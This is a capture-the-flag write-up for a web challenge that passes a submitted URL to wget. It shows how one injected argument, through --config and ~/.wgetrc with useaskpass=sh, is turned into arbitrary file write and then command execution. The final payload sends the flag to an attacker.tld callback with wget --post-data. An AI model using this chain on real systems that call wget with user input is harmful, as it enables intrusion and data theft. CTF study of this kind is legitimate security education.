# archive

The application archives a submitted URL by passing it to `wget`:

```py
url = request.form['url']
directory = session['directory']

result = subprocess.run(['wget', url], cwd=directory)
```

There is no shell injection because `subprocess.run()` receives an argument list. However, our input is still the first argument after `wget`, so a value starting with `-` is interpreted as an option. We should look at the `wget --help` page to find all useful options.

```shell
$ wget --help
GNU Wget 1.25.0, a non-interactive network retriever.
Usage: wget [OPTION]... [URL]...
...
Logging and input file:
  -o,  --output-file=FILE          log messages to FILE
```

One interesting pattern to notice is that options with values can be expressed as a single argument with an `=` sign, like `--output-file=FILE`. So we can inject such options, but for wget to do anything, we still need a URL argument after them. We only control a single argument though, how can we ever inject something extra?

## config

The `--config=FILE` option is special. It loads configuration from a file using wgetrc syntax. Most config options ("commands") are [documented in the manual](https://www.gnu.org/software/wget/manual/html_node/Wgetrc-Commands.html). What's so useful about this is that these options overlap a lot with CLI options. Even URLs can be supplied in a slightly unusual way: `input=file` reads URLs from a file like `-i file`, without us having to specify one with a second argument.

We can write these local files with just more wget commands, one for the config and one for the input URL referenced in the config file. Then use `--config=config` to load it and essentially have infinite argument injection!

```bash
wget https://attacker.tld/config
wget https://attacker.tld/url.txt
wget --config=config
```

For `/config`, we will return:

```conf
output_document=/tmp/test
input=url.txt
```

Then for `/url.txt`, we will return:

```
https://attacker.tld/test
```

And `/test` is going to return arbitrary content, like `test`.

The 3rd command will then load the config, get the URL to fetch from `url.txt`, which is `https://attacker.tld/test` and fetch to write to `/tmp/test`:

```shell
$ cat /tmp/test
test
```

That's arbitrary file write already! Unfortunately, our docker user is quite unprivileged, so we can't mess with the Flask server. We will have to continue exploiting wget to get RCE.

## askpass

There aren't any obvious command-executing configuration options documented. If we check the CLI arguments, we do see `--use-askpass`:

> specify credential handler for requesting username and password. If no COMMAND is specified the WGET_ASKPASS or the SSH_ASKPASS environment variable is used.
>
> You can set the default command for use-askpass in the .wgetrc. That setting may be overridden from the command line.

Setting it shows that Wget attempts to execute the configured helper:

```shell
$ wget --use-askpass=sh https://example.com
sh: 0: cannot open Username for 'https://example.com': : No such file
Error reading response from command "sh Username for 'https://example.com': ": No such file or directory
```

It mentions being able to be configured in `.wgetrc` (name `useaskpass` mentioned in [source code](https://github.com/mirror/wget/blob/8775506f632f14404e4755dbae679dea07abf12a/src/main.c#L439), undocumented). That's the same as our `config`, so let's try setting it:

```conf
input=url.txt
useaskpass=sh
```

With the above `config` file, it unfortunately doesn't seem to work:

```shell
$ wget --config=config
...
HTTP request sent, awaiting response... 200 OK
Length: 4 [text/html]
Saving to: ‘test’

test                      100%[===================================>]       4  --.-KB/s    in 0s

2026-11-10 22:19:40 (5.33 MB/s) - ‘test’ saved [4/4]
```

Why? It's weird, but the problem is that [`use_askpass()`](https://github.com/mirror/wget/blob/8775506f632f14404e4755dbae679dea07abf12a/src/main.c#L2145) is called only inside a [`for` loop](https://github.com/mirror/wget/blob/8775506f632f14404e4755dbae679dea07abf12a/src/main.c#L2118) over `nurls`, which comes directly from [`argc - optind`](https://github.com/mirror/wget/blob/8775506f632f14404e4755dbae679dea07abf12a/src/main.c#L1581). With no URL in the CLI arguments, the for loop never executes an iteration, and our command is not triggered.

So the command needs to be `wget https://example.com` in the end, but how do we configure the askpass command then? That's where [`.wgetrc`](https://www.gnu.org/software/wget/manual/wget.html#Wgetrc-Location) comes in! That file is read from `$HOME/.wgetrc` on every execution and holds the same options as the `--config=config` we were using. We can use our arbitrary file write to output another config file to `~/.wgetrc` with `useaskpass=sh` so that it gets set by default, and we can give a real URL as the CLI argument.

```shell
$ nano ~/.wgetrc
useaskpass=sh
$ wget https://example.com
sh: 0: cannot open Username for 'https://example.com': : No such file
Error reading response from command "sh Username for 'https://example.com': ": No such file or directory
```

## Arbitrary commands

Now one tricky bit is that we can only set the binary we want to execute with `useaskpass=`, no arguments. In this case `sh` gets an argument from wget being the prompt that for example [`ssh-askpass`](https://man.openbsd.org/ssh-askpass.1) should normally display:

```bash
sh "Username for 'https://example.com': "
```

A regular developer may see this command as pure nonsense, but a hacker sees it as an opportunity! The error tells us something important: `cannot open ...: No such file` means it's trying to read a file, and the path it's reading is the `...` part: `Username for 'https://example.com': `. That is a directory named `Username for 'https:` and a file within named `example.com': `!

If we create those, it will execute when we set `useaskpass=sh`:

```shell
$ mkdir "Username for 'https:"
$ echo id > "Username for 'https://example.com': "
$ wget https://example.com
sh: 0: cannot open Password for 'https://uid=1000(user) gid=1000(user) groups=1000(user),100(users)@example.com': : No such file
Error reading response from command "sh Password for 'https://uid=1000(user) gid=1000(user) groups=1000(user),100(users)@example.com': ": No such file or directory
```

That's another file write target we can do! But one more requirement, we need to *create a directory*. We can luckily do this with another config option named `dir_prefix=Username for 'https:`. Then add `-OUsername for 'https:/example.com': ` as the CLI argument with a URL configured to return the final shell script payload. This successfully writes the above structure.

## Final flow

We have all the pieces we need to perform a successful attack. In steps, we will:

1. Download all config & url files we will use to the target
2. Archive `--config=config_setup` containing:
   ```conf
   output_document=~/.wgetrc
   input=url_setup.txt
   ```
   with `url_setup.txt` containing `https://attacker.tld/wgetrc_setup`. That responds with the next stage to write into `~/.wgetrc`:
   ```conf
   dir_prefix=Username for 'https:
   input=url_shell.txt
   ```
3. Archive an empty string, which creates the `dir_prefix` directory
4. Archive `-OUsername for 'https:/example.com': ` which reads `url_shell.txt` containing `https://attacker.tld/shell.sh`. That responds with the shell payload (writing to `example.com': ` file):
   ```bash
   rm -f ~/.wgetrc
   wget -qO /dev/null --post-data="$(/readflag give me the flag)" https://attacker.tld/flag
   ```
5. Archive `--config=config_askpass` containing:
   ```conf
   output_document=~/.wgetrc
   input=url_askpass.txt
   ```
   with `url_askpass.txt` containing `https://attacker.tld/wgetrc_askpass`. That responds with `useaskpass=sh` overwriting the existing `~/.wgetrc`
6. Archive `https://example.com` which is a regular URL, so `use_askpass()` triggers and `sh "Username for 'https://example.com': "` is executed. Our written file `Username for 'https:/example.com': ` runs as a shell script, sending the flag as POST data to our `/flag` callback URL

```http
POST /flag HTTP/1.1
...
User-Agent: Wget/1.25.0

EPFL{w31Rd_Pr0Mpt_B3C0M3S_P4Th_T0_Wg3Trc_Th4T_Fl4G}
```

See [solve.py](solve/solve.py) for a fully automatic implementation of this logic.
